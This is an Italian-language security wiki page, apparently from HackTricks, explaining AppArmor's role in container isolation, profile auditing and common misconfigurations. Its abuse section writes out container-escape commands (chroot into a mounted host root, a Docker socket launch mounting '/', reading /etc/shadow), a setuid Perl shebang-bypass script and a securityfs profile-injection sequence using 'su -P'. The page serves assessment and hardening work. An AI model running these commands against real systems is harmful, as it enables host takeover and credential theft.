# AppArmor

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Panoramica

AppArmor è un sistema di **controllo obbligatorio degli accessi** che applica restrizioni tramite profili specifici per programma. A differenza dei tradizionali controlli DAC, che dipendono in larga misura dalla proprietà di utenti e gruppi, AppArmor consente al kernel di applicare una policy associata al processo stesso. Negli ambienti containerizzati, questo è importante perché un workload potrebbe disporre di privilegi tradizionali sufficienti per tentare un’azione e vedersela comunque negare, poiché il suo profilo AppArmor non consente il percorso, il mount, il comportamento di rete o l’uso della capability in questione.

Il concetto più importante da tenere presente è che AppArmor è **basato sui percorsi**. Gestisce l’accesso al filesystem tramite regole sui percorsi, anziché tramite etichette come fa SELinux. Questo lo rende accessibile e potente, ma significa anche che i bind mount e le strutture alternative dei percorsi richiedono particolare attenzione. Se lo stesso contenuto dell’host diventa raggiungibile tramite un percorso diverso, l’effetto della policy potrebbe non essere quello inizialmente previsto dall’operatore.

## <span class="translation-source-anchor" id="role-in-container-isolation"></span>Ruolo nell’isolamento dei container

Le verifiche di sicurezza dei container spesso si fermano alle capability e a seccomp, ma AppArmor continua a essere importante anche dopo questi controlli. Immagina un container con più privilegi del dovuto o un workload che, per ragioni operative, aveva bisogno di una capability aggiuntiva. AppArmor può comunque limitare l’accesso ai file, il comportamento dei mount, la rete e le modalità di esecuzione, bloccando i percorsi di abuso più evidenti. Ecco perché disabilitare AppArmor «solo per far funzionare l’applicazione» può trasformare silenziosamente una configurazione semplicemente rischiosa in una attivamente sfruttabile.

## <span class="translation-source-anchor" id="lab"></span>Laboratorio

Per verificare se AppArmor è attivo sull’host, usa:

```bash
aa-status 2>/dev/null || apparmor_status 2>/dev/null
cat /sys/module/apparmor/parameters/enabled 2>/dev/null
```

Per vedere con quale profilo è in esecuzione il processo corrente del container:

```bash
docker run --rm ubuntu:24.04 cat /proc/self/attr/current
docker run --rm --security-opt apparmor=unconfined ubuntu:24.04 cat /proc/self/attr/current
```

La differenza è significativa. Nel caso normale, il processo dovrebbe mostrare un contesto AppArmor associato al profilo scelto dal runtime. Nel caso non confinato, questo ulteriore livello di restrizione scompare.

Puoi anche verificare cosa Docker ritiene di aver applicato:

```bash
docker inspect <container> | jq '.[0].AppArmorProfile'
```

## <span class="translation-source-anchor" id="runtime-usage"></span>Uso dei runtime

Docker può applicare un profilo AppArmor predefinito o personalizzato, se l’host lo supporta. Podman può integrarsi con AppArmor anche nei sistemi basati su AppArmor, sebbene nelle distribuzioni incentrate su SELinux spesso sia quest’ultimo sistema MAC a svolgere il ruolo principale. Kubernetes può rendere disponibili le policy AppArmor a livello di workload sui nodi che supportano effettivamente AppArmor. Anche LXC e gli ambienti correlati per i container di sistema della famiglia Ubuntu fanno ampio uso di AppArmor.

Il punto pratico è che AppArmor non è una «funzionalità di Docker». È una funzionalità del kernel host che diversi runtime possono scegliere di applicare. Se l’host non la supporta o si chiede al runtime di eseguire senza restrizioni, la protezione presunta in realtà non c’è.

Per Kubernetes, l’API moderna è `securityContext.appArmorProfile`. A partire da Kubernetes `v1.30`, le vecchie annotazioni beta di AppArmor sono deprecate. Sugli host supportati, `RuntimeDefault` è il profilo predefinito, mentre `Localhost` indica un profilo che deve essere già caricato sul nodo. Questo è importante in fase di revisione, perché un manifest può sembrare compatibile con AppArmor pur dipendendo interamente dal supporto del nodo e dai profili precaricati.<sup>[[1]](#references)</sup>

Un dettaglio operativo sottile ma utile è che impostare esplicitamente `appArmorProfile.type: RuntimeDefault` è più rigoroso che omettere semplicemente il campo. Se il campo è impostato esplicitamente e il nodo non supporta AppArmor, l’ammissione dovrebbe fallire. Se il campo viene omesso, il workload potrebbe comunque essere eseguito su un nodo senza AppArmor, semplicemente senza ricevere questo ulteriore livello di confinamento. Dal punto di vista di un aggressore, questo è un buon motivo per verificare sia il manifest sia lo stato effettivo del nodo.<sup>[[1]](#references)</sup>

Sugli host con AppArmor in grado di eseguire Docker, il profilo predefinito più noto è `docker-default`. Questo profilo viene generato dal modello AppArmor di Moby ed è importante perché spiega perché alcune PoC basate sulle capability continuano a fallire in un container predefinito. In linea generale, `docker-default` consente il normale traffico di rete, nega le scritture in gran parte di `/proc`, nega l’accesso alle parti sensibili di `/sys`, blocca le operazioni di mount e limita ptrace, impedendo che sia uno strumento generico per sondare l’host. Capire questa configurazione di base aiuta a distinguere tra «il container ha `CAP_SYS_ADMIN`» e «il container può effettivamente usare questa capability sulle interfacce del kernel che mi interessano».

## <span class="translation-source-anchor" id="profile-management"></span>Gestione dei profili

I profili AppArmor sono solitamente memorizzati in `/etc/apparmor.d/`. Una convenzione di denominazione comune consiste nel sostituire le barre nel percorso dell’eseguibile con dei punti. Per esempio, un profilo per `/usr/bin/man` viene comunemente memorizzato come `/etc/apparmor.d/usr.bin.man`. Questo dettaglio è importante sia in fase di difesa sia di valutazione: una volta noto il nome del profilo attivo, spesso è possibile individuare rapidamente il file corrispondente sull’host.

Tra i comandi utili per la gestione sull’host ci sono:

```bash
aa-status
aa-enforce
aa-complain
apparmor_parser
aa-genprof
aa-logprof
aa-mergeprof
```

Questi comandi sono importanti in un riferimento alla sicurezza dei container perché spiegano come i profili vengono effettivamente creati, caricati, impostati in modalità complain e modificati in seguito a cambiamenti dell’applicazione. Se un operatore ha l’abitudine di impostare i profili in modalità complain durante la risoluzione dei problemi e dimentica di ripristinare l’applicazione delle regole, il container può sembrare protetto nella documentazione, ma comportarsi nella realtà in modo molto meno restrittivo.

### <span class="translation-source-anchor" id="building-and-updating-profiles"></span>Creazione e aggiornamento dei profili

`aa-genprof` può osservare il comportamento dell’applicazione e aiutare a generare interattivamente un profilo:

```bash
sudo aa-genprof /path/to/binary
/path/to/binary
```

`aa-easyprof` può generare un profilo modello che in seguito può essere caricato con `apparmor_parser`:

```bash
sudo aa-easyprof /path/to/binary
sudo apparmor_parser -a /etc/apparmor.d/path.to.binary
```

Quando il binario cambia e la policy deve essere aggiornata, `aa-logprof` può riprodurre i dinieghi rilevati nei log e aiutare l’operatore a decidere se consentirli o negarli:

```bash
sudo aa-logprof
```

### <span class="translation-source-anchor" id="logs"></span>Registri

I dinieghi di AppArmor sono spesso visibili tramite `auditd`, syslog o strumenti come `aa-notify`:

```bash
sudo aa-notify -s 1 -v
```

Questo è utile sia dal punto di vista operativo sia da quello offensivo. I difensori lo usano per perfezionare i profili. Gli attaccanti lo usano per scoprire quale percorso o operazione esatta viene negata e se AppArmor è il controllo che blocca una catena di exploit.

### <span class="translation-source-anchor" id="identifying-the-exact-profile-file"></span>Individuare il file del profilo esatto

Quando un runtime mostra il nome di un profilo AppArmor specifico per un container, spesso è utile ricondurre quel nome al file del profilo su disco:

```bash
docker inspect <container> | grep AppArmorProfile
find /etc/apparmor.d/ -maxdepth 1 -name '*<profile-name>*' 2>/dev/null
```

Ciò è particolarmente utile durante l’analisi lato host, perché colma il divario tra «il container dichiara di essere in esecuzione con il profilo `lowpriv`» e «le regole effettive si trovano in questo specifico file, che può essere verificato o ricaricato».

### <span class="translation-source-anchor" id="high-signal-rules-to-audit"></span>Regole ad alto valore informativo da verificare

Quando puoi leggere un profilo, non fermarti alle semplici righe `deny`. Diversi tipi di regole modificano in modo sostanziale l’efficacia di AppArmor contro un tentativo di evasione dal container:<sup>[[2]](#references)</sup>

- `ux` / `Ux`: eseguono il binario di destinazione senza confinamento. Se un helper, una shell o un interprete raggiungibile è consentito con `ux`, di solito è la prima cosa da verificare.
- `px` / `Px` e `cx` / `Cx`: effettuano transizioni di profilo all’esecuzione. Non sono automaticamente problematiche, ma vale la pena verificarle, perché una transizione potrebbe portare a un profilo molto più permissivo di quello corrente.
- `change_profile`: consente a un’attività di passare a un altro profilo caricato, immediatamente o alla successiva esecuzione. Se il profilo di destinazione è meno restrittivo, questo può diventare la via di fuga prevista da un dominio restrittivo.
- `flags=(complain)`, `flags=(unconfined)` o la più recente `flags=(prompt)`: dovrebbero modificare il livello di fiducia da riporre nel profilo. `complain` registra i dinieghi invece di applicarli, `unconfined` rimuove il confine e `prompt` dipende da un processo decisionale nello spazio utente anziché da un diniego applicato esclusivamente dal kernel.
- `userns` o `userns create,`: le policy AppArmor più recenti possono mediare la creazione di namespace utente. Se il profilo di un container lo consente esplicitamente, i namespace utente annidati restano possibili anche quando la piattaforma usa AppArmor come parte della propria strategia di hardening.

Un grep utile sul lato host:

```bash
grep -REn '(^|[[:space:]])(ux|Ux|px|Px|cx|Cx|pix|Pix|cix|Cix|pux|PUx|cux|CUx|change_profile|userns)\b|flags=\(.*(complain|unconfined|prompt).*\)' /etc/apparmor.d 2>/dev/null
```

Questo tipo di verifica è spesso più utile che esaminare centinaia di normali regole sui file. Se un’evasione dipende dall’esecuzione di un helper, dall’ingresso in un nuovo namespace o dalla fuga verso un profilo meno restrittivo, spesso la risposta è nascosta in queste regole orientate alle transizioni, anziché nelle ovvie righe del tipo `deny /etc/shadow r`.

## <span class="translation-source-anchor" id="misconfigurations"></span>Configurazioni errate

L’errore più evidente è `apparmor=unconfined`. Spesso gli amministratori lo impostano mentre eseguono il debug di un’applicazione che non funziona perché il profilo ha correttamente bloccato qualcosa di pericoloso o imprevisto. Se il flag resta in produzione, l’intero livello MAC viene di fatto rimosso.

Un altro problema più sottile è presumere che i bind mount siano innocui perché i permessi dei file sembrano normali. Poiché AppArmor si basa sui percorsi, esporre percorsi dell’host sotto punti di mount alternativi può interagire negativamente con le regole basate sui percorsi. Un terzo errore è dimenticare che il nome di un profilo in un file di configurazione conta ben poco se il kernel dell’host non applica realmente AppArmor.

## <span class="translation-source-anchor" id="abuse"></span>Sfruttare

Quando AppArmor non è più attivo, le operazioni prima vincolate potrebbero riuscire all’improvviso: leggere percorsi sensibili tramite bind mount, accedere a parti di procfs o sysfs che avrebbero dovuto restare più difficili da usare, eseguire operazioni relative ai mount, se anche le capability e seccomp lo consentono, oppure usare percorsi che un profilo normalmente negherebbe. AppArmor è spesso il meccanismo che spiega perché un tentativo di evasione basato sulle capability «dovrebbe funzionare» sulla carta, ma poi fallisce nella pratica. Rimuovendo AppArmor, lo stesso tentativo potrebbe iniziare ad avere successo.

Se sospetti che AppArmor sia il principale ostacolo a una catena di attacco basata su path traversal, bind mount o mount, il primo passo è solitamente confrontare cosa diventa accessibile con e senza un profilo. Per esempio, se un percorso dell’host è montato all’interno del container, inizia verificando se riesci ad attraversarlo e leggerlo:

```bash
cat /proc/self/attr/current
find /host -maxdepth 2 -ls 2>/dev/null | head
find /host/etc -maxdepth 1 -type f 2>/dev/null | head
```

Se il container dispone anche di una capability pericolosa come `CAP_SYS_ADMIN`, uno dei test più pratici consiste nel verificare se AppArmor è il controllo che blocca le operazioni di mount o l’accesso ai filesystem sensibili del kernel:

```bash
capsh --print | grep cap_sys_admin
mount | head
mkdir -p /tmp/testmnt
mount -t proc proc /tmp/testmnt 2>/dev/null || echo "mount blocked"
mount -t tmpfs tmpfs /tmp/testmnt 2>/dev/null || echo "tmpfs blocked"
```

Negli ambienti in cui un percorso dell’host è già disponibile tramite un bind mount, la rimozione di AppArmor può anche trasformare un problema di divulgazione di informazioni in sola lettura in un accesso diretto ai file dell’host:

```bash
ls -la /host/root 2>/dev/null
cat /host/etc/shadow 2>/dev/null | head
find /host/var/run -maxdepth 2 -name '*.sock' 2>/dev/null
```

Il senso di questi comandi non è che AppArmor, da solo, provochi l’evasione. È che, una volta rimosso AppArmor, molti percorsi di abuso basati su filesystem e mount diventano subito verificabili.

### <span class="translation-source-anchor" id="full-example-apparmor-disabled--host-root-mounted"></span>Esempio completo: AppArmor disabilitato e root dell’host montata

Se la root dell’host è già montata nel container tramite bind mount in `/host`, rimuovere AppArmor può trasformare un percorso di abuso del filesystem bloccato in una completa evasione dal container:

```bash
cat /proc/self/attr/current
ls -la /host
chroot /host /bin/bash 2>/dev/null || /host/bin/bash -p
```

Quando la shell viene eseguita tramite il filesystem dell’host, il workload ha di fatto oltrepassato il confine del container:

```bash
id
hostname
cat /etc/shadow | head
```

### <span class="translation-source-anchor" id="full-example-apparmor-disabled--runtime-socket"></span>Esempio completo: AppArmor disabilitato e socket del runtime

Se il vero ostacolo era AppArmor applicato allo stato del runtime, un socket montato può bastare per una completa evasione:

```bash
find /host/run /host/var/run -maxdepth 2 -name docker.sock 2>/dev/null
docker -H unix:///host/var/run/docker.sock run --rm -it -v /:/mnt ubuntu chroot /mnt bash 2>/dev/null
```

Il percorso esatto dipende dal punto di mount, ma il risultato finale è lo stesso: AppArmor non impedisce più l’accesso all’API del runtime, che può avviare un container in grado di compromettere l’host.

### <span class="translation-source-anchor" id="full-example-path-based-bind-mount-bypass"></span>Esempio completo: elusione del bind mount basata sul percorso

Poiché AppArmor si basa sui percorsi, proteggere `/proc/**` non protegge automaticamente gli stessi contenuti di procfs dell’host quando sono raggiungibili tramite un percorso diverso:

```bash
mount | grep '/host/proc'
find /host/proc/sys -maxdepth 3 -type f 2>/dev/null | head -n 20
cat /host/proc/sys/kernel/core_pattern 2>/dev/null
```

L’impatto dipende da cosa è stato montato esattamente e dal fatto che il percorso alternativo aggiri anche altri controlli, ma questo schema è uno dei motivi più chiari per cui AppArmor va valutato insieme alla configurazione dei mount, non isolatamente.

### <span class="translation-source-anchor" id="full-example-shebang-bypass"></span>Esempio completo: elusione tramite shebang

AppArmor può associare un profilo al percorso dello script eseguito, anziché all’interprete indicato dal suo shebang. Al contrario, invocare direttamente l’interprete può selezionare il profilo dell’interprete. Un [manutentore di AppArmor descrive questa distinzione](https://bugs.launchpad.net/apparmor/+bug/1911431). Un esempio storico riguardava uno script la cui prima riga indicava un interprete confinato:

```bash
cat <<'EOF' > /tmp/test.pl
#!/usr/bin/perl
use POSIX qw(setuid);
POSIX::setuid(0);
exec "/bin/sh";
EOF
chmod +x /tmp/test.pl
/tmp/test.pl
```

L’esempio è soltanto un caso potenziale in cui la capability del file dell’interprete può diventare effettiva e l’associazione effettiva dello script tramite exec consente l’operazione. Verifica la policy caricata e l’etichetta del processo, il capability bounding set, `no_new_privs` e lo stato `nosuid` del mount; il solo nome di un file di profilo o l’elenco `cap_setuid+ep` non dimostrano che una transizione sia effettivamente utilizzabile. Le catene di interpreti e i percorsi di esecuzione alternativi meritano una verifica separata.

## <span class="translation-source-anchor" id="policy-control-files-as-a-privileged-write-primitive"></span>File di controllo delle policy come primitive di scrittura privilegiata

Sui kernel AppArmor vulnerabili, un utente non privilegiato può aprire in scrittura il file `.load`, `.replace` o `.remove` di securityfs, ma una `write()` diretta fallisce perché il permesso di amministrazione delle policy viene verificato al momento della scrittura. Se un helper setuid eredita quel descrittore come stdout o stderr e vi scrive byte controllati da un aggressore, il kernel vede le credenziali dell'helper. Questo rende l'helper uno *scrittore privilegiato* dei dati delle policy, non concede in generale i privilegi di root a chi lo invoca. Qualys ha dimostrato che `su -P` può inoltrare byte da un comando eseguito come lo stesso utente tramite il suo percorso PTY privilegiato; questo metodo richiede che per l'account dell'utente sia impostata una password. Verificate le correzioni del kernel e di `su` installate, invece di considerare la modalità di un file scrivibile da tutti una prova di vulnerabilità.<sup>[[3]](#references)[[4]](#references)</sup>

In un ambiente di laboratorio usa e getta con un kernel e un helper vulnerabili, questo crea e poi rimuove un profilo di test. La shell apre ciascun file di controllo prima che `su` vi scriva; `stty raw` impedisce all'inoltro PTY di alterare i byte del profilo compilato. Non eseguite il test su un profilo di produzione.<sup>[[3]](#references)</sup>

```bash
printf '/usr/bin/true {\n}\n' > /tmp/ht-aa-probe
apparmor_parser -K -o /tmp/ht-aa-probe.pf /tmp/ht-aa-probe
su -P -c 'stty raw && cat /tmp/ht-aa-probe.pf' "$USER" > /sys/kernel/security/apparmor/.load
grep '/usr/bin/true ' /sys/kernel/security/apparmor/profiles
su -P -c 'stty raw && printf %s /usr/bin/true' "$USER" > /sys/kernel/security/apparmor/.remove
```

La stessa primitiva può sostituire un profilo esistente. Per esempio, un profilo che consente `userns` a un launcher può rimuovere una restrizione AppArmor sugli spazi dei nomi utente, ma non concede capacità root sull'host; i sysctl effettivi degli spazi dei nomi e gli altri controlli restano importanti. Può anche rimuovere il confinamento di un processo bersaglio. Consultate i [controlli di esposizione del kernel](../../../main-system-information/kernel-vulnerability-assessment.md) e la [panoramica sull'hardening di Linux](../../../) per il più ampio flusso di lavoro di escalation dei privilegi.<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>Verifiche

Lo scopo di questi controlli è rispondere rapidamente a tre domande: AppArmor è abilitato sull'host? Il processo corrente è confinato? Il runtime ha effettivamente applicato un profilo a questo container?

```bash
cat /proc/self/attr/current                         # Current AppArmor label for this process
aa-status 2>/dev/null                              # Host-wide AppArmor status and loaded/enforced profiles
docker inspect <container> | jq '.[0].AppArmorProfile'   # Profile the runtime says it applied
find /etc/apparmor.d -maxdepth 1 -type f 2>/dev/null | head -n 50   # Host-side profile inventory when visible
cat /sys/kernel/security/apparmor/profiles 2>/dev/null | sort | head -n 50   # Loaded profiles straight from securityfs
grep -REn '(^|[[:space:]])(ux|Ux|px|Px|cx|Cx|pix|Pix|cix|Cix|pux|PUx|cux|CUx|change_profile|userns)\b|flags=\(.*(complain|unconfined|prompt).*\)' /etc/apparmor.d 2>/dev/null
```

Ecco cosa è interessante:

- Se `/proc/self/attr/current` mostra `unconfined`, il workload non beneficia del confinamento di AppArmor.
- Se `aa-status` indica che AppArmor è disabilitato o non caricato, qualsiasi nome di profilo nella configurazione del runtime è perlopiù cosmetico.
- Se `docker inspect` mostra `unconfined` o un profilo personalizzato inatteso, spesso è per questo che funziona un percorso di abuso basato sul filesystem o sui mount.
- Se `/sys/kernel/security/apparmor/profiles` non contiene il profilo previsto, la configurazione del runtime o dell'orchestratore, da sola, non basta.
- Se un profilo che dovrebbe essere hardened contiene regole come `ux`, `change_profile` estese, `userns` o `flags=(complain)`, il confine di sicurezza effettivo può essere molto più debole di quanto suggerisca il nome del profilo.

Se un container dispone già di privilegi elevati per ragioni operative, mantenere AppArmor abilitato spesso fa la differenza tra un'eccezione controllata e una violazione della sicurezza molto più ampia.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Impostazioni predefinite del runtime

| Runtime / piattaforma | Stato predefinito | Comportamento predefinito | Indebolimenti manuali comuni |
| --- | --- | --- | --- |
| Motore Docker | Abilitato per impostazione predefinita sugli host compatibili con AppArmor | Usa il profilo AppArmor `docker-default`, salvo diversa configurazione | `--security-opt apparmor=unconfined`, `--security-opt apparmor=<profile>`, `--privileged` |
| Podman | Dipende dall'host | AppArmor è supportato tramite `--security-opt`, ma il valore predefinito esatto dipende dall'host/runtime ed è meno universale del profilo `docker-default` documentato da Docker | `--security-opt apparmor=unconfined`, `--security-opt apparmor=<profile>`, `--privileged` |
| Kubernetes | Impostazione predefinita condizionale | Se `appArmorProfile.type` non è specificato, il valore predefinito è `RuntimeDefault`, ma viene applicato solo quando AppArmor è abilitato sul nodo | `securityContext.appArmorProfile.type: Unconfined`, `securityContext.appArmorProfile.type: Localhost` con un profilo debole, nodi senza supporto per AppArmor |
| containerd / CRI-O in Kubernetes | Dipende dal supporto del nodo/runtime | I runtime comunemente supportati da Kubernetes supportano AppArmor, ma l'applicazione effettiva dipende comunque dal supporto del nodo e dalle impostazioni del workload | Come nella riga Kubernetes; anche la configurazione diretta del runtime può escludere completamente AppArmor |

Per AppArmor, la variabile più importante è spesso l'**host**, non solo il runtime. Un'impostazione del profilo in un manifest non crea confinamento su un nodo in cui AppArmor non è abilitato.



## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Contesto di sicurezza Kubernetes: campi del profilo AppArmor e comportamento in base al supporto del nodo](https://kubernetes.io/docs/tasks/configure-pod-container/security-context/)
- [2] [Pagina man `apparmor.d(5)` di Ubuntu 24.04: transizioni exec, `change_profile`, `userns` e flag dei profili](https://manpages.ubuntu.com/manpages/noble/en/man5/apparmor.d.5.html)
- [3] [Avviso tecnico di Qualys su CrackArmor](https://cdn2.qualys.com/advisory/2026/03/10/crack-armor.txt)
- [4] [Base di conoscenze sulle vulnerabilità CrackArmor di Ubuntu](https://ubuntu.com/security/vulnerabilities/crackarmor)
{{#include ../../../../banners/hacktricks-training.md}}
